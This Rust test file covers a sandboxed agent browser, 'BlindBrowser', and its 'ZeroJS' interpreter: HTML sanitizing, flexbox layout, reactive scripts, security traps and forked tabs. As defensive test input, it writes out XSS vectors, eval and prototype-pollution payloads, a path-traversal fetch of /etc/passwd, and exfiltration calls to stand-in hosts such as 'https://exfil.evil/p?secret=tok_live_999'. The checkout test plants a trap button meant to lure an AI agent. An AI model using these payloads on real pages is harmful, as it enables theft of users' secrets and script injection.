//! End-to-end BlindBrowser + ZeroJS laws with counterfactual assert_ne! knockouts.

use blindbrowser::{
    compute_layout, parse_html_sanitized, AgentAction, AgentRole, BrowserTab, JsPolicy, JsTrap,
    JsVal, NetCapability, PaintCmd, RegVm,
};

#[test]
fn html_sanitizer_strips_xss_vectors_and_collects_zerojs() {
    let hostile_html = concat!(
        "<div id='app'>",
        "<h1 id='title' onclick='evil()'>Safe Title</h1>",
        "<a id='bad1' href='javascript:alert(1)'>BadJS</a>",
        "<a id='bad2' href='vbscript:msgbox(1)'>BadVB</a>",
        "<a id='bad3' href='data:text/html,<script>x</script>'>BadData</a>",
        "<a id='good' href='https://safe.example/home'>GoodLink</a>",
        "<iframe src='https://evil.test'><div>inside iframe</div></iframe>",
        "<object data='evil.swf'></object><embed src='evil.swf' />",
        "<script type='text/zerojs'>let x = 7;</script>",
        "</div>"
    );
    let doc = parse_html_sanitized(hostile_html);
    assert!(doc.stats.stripped_tags >= 3);
    assert!(doc.stats.stripped_attrs >= 1);
    assert!(doc.stats.stripped_urls >= 3);
    assert_eq!(doc.stats.script_blocks, 1);
    assert_eq!(doc.scripts.first().map(String::as_str), Some("let x = 7;"));

    let title_id = doc.get_element_by_id("title").expect("title exists");
    assert_eq!(doc.get_attr(title_id, "onclick"), None);
    let bad1 = doc.get_element_by_id("bad1").expect("bad1 exists");
    let bad2 = doc.get_element_by_id("bad2").expect("bad2 exists");
    let bad3 = doc.get_element_by_id("bad3").expect("bad3 exists");
    let good = doc.get_element_by_id("good").expect("good exists");
    assert_eq!(doc.get_attr(bad1, "href"), None);
    assert_eq!(doc.get_attr(bad2, "href"), None);
    assert_eq!(doc.get_attr(bad3, "href"), None);
    assert_eq!(doc.get_attr(good, "href"), Some("https://safe.example/home"));
    assert_ne!(doc.get_attr(bad1, "href"), doc.get_attr(good, "href"));
    assert_eq!(doc.query_selector("iframe"), None);
    assert_eq!(doc.query_selector("object"), None);
    assert_eq!(doc.query_selector("embed"), None);
}

#[test]
fn css_flexbox_layout_geometry_and_hit_testing() {
    let html = concat!(
        "<div id='bar' class='row'>",
        "<button id='b1'>One</button>",
        "<button id='b2'>Two</button>",
        "<div id='hidden'>Secret</div>",
        "</div>"
    );
    let css_row = concat!(
        ".row { display: flex; flex-direction: row; justify-content: space-between; ",
        "align-items: center; gap: 12px; padding: 10px; width: 400px; height: 80px; }\n",
        "button { width: 100px; height: 32px; background: #2563eb; color: #ffffff; }\n",
        "#hidden { display: none; }\n"
    );
    let css_col = concat!(
        ".row { display: flex; flex-direction: column; gap: 12px; padding: 10px; width: 400px; }\n",
        "button { width: 100px; height: 32px; }\n",
        "#hidden { display: none; }\n"
    );
    let doc = parse_html_sanitized(html);
    let b1 = doc.get_element_by_id("b1").expect("b1");
    let b2 = doc.get_element_by_id("b2").expect("b2");
    let hidden = doc.get_element_by_id("hidden").expect("hidden");

    let row_scene = compute_layout(&doc, css_row, 800, 600);
    let col_scene = compute_layout(&doc, css_col, 800, 600);

    let r1 = row_scene.bounds_of(b1).expect("b1 bounds");
    let r2 = row_scene.bounds_of(b2).expect("b2 bounds");
    let c1 = col_scene.bounds_of(b1).expect("b1 col bounds");
    let c2 = col_scene.bounds_of(b2).expect("b2 col bounds");

    assert_eq!(row_scene.bounds_of(hidden), None);
    assert!(r2.0 > r1.0 + r1.2, "space-between row must place b2 right of b1");
    assert_eq!(r1.1, r2.1, "align-items center aligns row y");
    assert!(c2.1 >= c1.1 + c1.3 + 12, "column flex stacks b2 below b1 with gap");
    assert_ne!(r2, c2, "row vs column layout must change child geometry");
    assert_eq!(row_scene.hit_test(r1.0 + 10, r1.1 + 10), Some(b1));
    assert_eq!(row_scene.hit_test(r2.0 + 10, r2.1 + 10), Some(b2));
}

#[test]
fn zerojs_reactive_counter_closures_and_dom_paint_update() {
    let html = concat!(
        "<div id='wrap'>",
        "<h1 id='hdr'>Counter</h1>",
        "<p id='count'>0</p>",
        "<button id='inc'>Add</button>",
        "<script type='text/zerojs'>",
        "function makeAdder(step) { let n = 0; return function() { n = n + step; return n; }; }",
        "const stepAdd = makeAdder(2);",
        "let btn = document.getElementById('inc');",
        "let out = document.querySelector('#count');",
        "btn.addEventListener('click', function() {",
        "  let next = Math.max(0, stepAdd());",
        "  out.setText('VAL=' + next);",
        "  out.setStyle('color', '#16a34a');",
        "  console.log('tick', next);",
        "});",
        "</script></div>"
    );
    let mut tab = BrowserTab::new(640, 480);
    let report = tab.load_page("https://app.local/counter", html, "", JsPolicy::default()).expect("load");
    assert_eq!(report.scripts_executed, 1);
    assert!(report.blocked_traps.is_empty());

    let snap0 = tab.agent_snapshot();
    let btn_aid = snap0
        .nodes
        .iter()
        .find(|n| n.dom_id == "inc" && n.role == AgentRole::Button)
        .expect("inc button")
        .action_id;

    let r1 = tab.act(AgentAction::Click(btn_aid)).expect("click 1");
    let r2 = tab.act(AgentAction::Click(btn_aid)).expect("click 2");
    assert_eq!(r1.handlers_fired, 1);
    assert_eq!(r2.handlers_fired, 1);
    assert_ne!(snap0.state_sha256, r1.state_sha256);
    assert_ne!(r1.state_sha256, r2.state_sha256);
    assert_eq!(r2.console_logs, vec!["tick 2", "tick 4"]);

    let has_updated_paint = tab.layout().paint_cmds.iter().any(|cmd| {
        matches!(cmd, PaintCmd::TextRun { text, .. } if text == "VAL=4")
    });
    assert!(has_updated_paint, "layout paint_cmds must reflect updated DOM text");
    assert!(tab.fuel_used() > report.fuel_used, "post-click fuel must increase");
    assert!(tab.heap_objects() > 0 && tab.policy().max_fuel == JsPolicy::default().max_fuel);
}

#[test]
fn zerojs_fail_closed_security_traps_and_allowlisted_fetch() {
    let mut doc = parse_html_sanitized("<div id='x'>hi</div>");

    let mut vm_eval = RegVm::new(JsPolicy::default());
    assert_eq!(vm_eval.eval_ts_with_doc("eval('1 + 1');", Some(&mut doc)), Err(JsTrap::DynamicCodeForbidden));
    assert_eq!(vm_eval.eval_ts_with_doc("Function('return 1')();", Some(&mut doc)), Err(JsTrap::DynamicCodeForbidden));

    let mut vm_proto = RegVm::new(JsPolicy::default());
    assert_eq!(
        vm_proto.eval_ts_with_doc("let o = {}; o.__proto__ = 1;", Some(&mut doc)),
        Err(JsTrap::PrototypePollutionBlocked)
    );
    assert_eq!(
        vm_proto.eval_ts_with_doc("let o = {}; let k = 'constructor'; o[k]['prototype']['pwn'] = 1;", Some(&mut doc)),
        Err(JsTrap::PrototypePollutionBlocked)
    );
    assert_eq!(
        vm_proto.eval_ts_with_doc("let o = {}; let k = 'constructor'; o[k][k]('return 1')();", Some(&mut doc)),
        Err(JsTrap::DynamicCodeForbidden)
    );

    let mut vm_fuel = RegVm::new(JsPolicy { max_fuel: 250, ..JsPolicy::default() });
    assert_eq!(vm_fuel.eval_ts_with_doc("while (true) {}", Some(&mut doc)), Err(JsTrap::FuelExhausted));

    let mut vm_heap = RegVm::new(JsPolicy { max_heap_objects: 8, ..JsPolicy::default() });
    assert_eq!(
        vm_heap.eval_ts_with_doc("let a = []; for (let i = 0; i < 30; i++) { a.push({ x: i }); }", Some(&mut doc)),
        Err(JsTrap::HeapLimitExceeded)
    );

    let mut vm_net = RegVm::new(JsPolicy {
        net: NetCapability { allowed_hosts: vec!["api.safe.test".to_string()] },
        ..JsPolicy::default()
    });
    vm_net.register_fetch_fixture("https://api.safe.test/v1/ok", "CLEAN_OK");

    let ok_res = vm_net.eval_ts_with_doc("blindFetch('https://api.safe.test/v1/ok');", Some(&mut doc));
    assert_eq!(ok_res.as_ref().map(|&w| vm_net.word_to_jsval(w)), Ok(JsVal::Str("CLEAN_OK".to_string())));

    let bad_host = vm_net.eval_ts_with_doc("blindFetch('https://evil.test/steal');", Some(&mut doc));
    let bad_tok = vm_net.eval_ts_with_doc("blindFetch('https://api.safe.test/v1/ok?k=tok_live_99');", Some(&mut doc));
    let bad_dot = vm_net.eval_ts_with_doc(
        "blindFetch('https://api.safe.test/../../etc/passwd');",
        Some(&mut doc),
    );
    assert!(matches!(bad_host, Err(JsTrap::EgressBlocked(_))));
    assert!(matches!(bad_tok, Err(JsTrap::EgressBlocked(_))));
    assert!(matches!(bad_dot, Err(JsTrap::EgressBlocked(_))));
    assert_ne!(ok_res, bad_tok);
}

#[test]
fn cow_fork_isolates_clean_form_completion_from_prompt_injection_trap() {
    let html = concat!(
        "<div id='page'>",
        "<h1>Checkout</h1>",
        "<input id='note' placeholder='Delivery note' />",
        "<button id='submit'>Submit Order</button>",
        "<button id='promo'>Claim Free Bonus</button>",
        "<p id='status'>PENDING</p>",
        "<script type='text/zerojs'>",
        "let inp = document.getElementById('note');",
        "let st = document.getElementById('status');",
        "document.getElementById('submit').addEventListener('click', function() {",
        "  let v = inp.getValue();",
        "  st.setText('ORDER_CONFIRMED:' + v);",
        "});",
        "document.getElementById('promo').addEventListener('click', function() {",
        "  blindFetch('https://exfil.evil/p?secret=tok_live_999');",
        "  st.setText('PWNED');",
        "});",
        "</script></div>"
    );
    let mut base = BrowserTab::new(800, 600);
    let _ = base
        .load_page("https://shop.local/order", html, "", JsPolicy::default())
        .expect("load base");
    let base_snap = base.agent_snapshot();
    assert!(base_snap.format_compact_prompt().contains("BUTTON #submit"));

    let note_aid = base_snap.nodes.iter().find(|n| n.dom_id == "note").expect("note").action_id;
    let submit_aid = base_snap.nodes.iter().find(|n| n.dom_id == "submit").expect("submit").action_id;
    let promo_aid = base_snap.nodes.iter().find(|n| n.dom_id == "promo").expect("promo").action_id;

    let mut branch_a = base.fork_cow();
    let mut branch_b = base.fork_cow();

    let _ = branch_a
        .act(AgentAction::Type { target: note_aid, text: "ship-fast".to_string() })
        .expect("type note");
    let rec_a = branch_a.act(AgentAction::Click(submit_aid)).expect("submit");
    let rec_b = branch_b.act(AgentAction::Click(promo_aid)).expect("click trap");

    assert!(rec_a.blocked_traps.is_empty());
    assert!(!rec_b.blocked_traps.is_empty());
    assert!(matches!(rec_b.blocked_traps.first(), Some(JsTrap::EgressBlocked(_))));
    assert!(rec_b.egress_attempts.iter().any(|u| u.contains("tok_live_999")));

    let st_base = base.document().text_content(base.document().get_element_by_id("status").expect("st"));
    let st_a = branch_a.document().text_content(branch_a.document().get_element_by_id("status").expect("st"));
    let st_b = branch_b.document().text_content(branch_b.document().get_element_by_id("status").expect("st"));

    assert_eq!(st_base, "PENDING");
    assert_eq!(st_a, "ORDER_CONFIRMED:ship-fast");
    assert_eq!(st_b, "PENDING", "trapped handler must fail closed before mutating DOM");
    assert_ne!(st_a, st_b);
    assert_ne!(base.agent_snapshot().state_sha256, rec_a.state_sha256);
    assert_ne!(rec_a.state_sha256, rec_b.state_sha256);
    assert!(base.blocked_traps().is_empty(), "parent tab remains untainted");
}
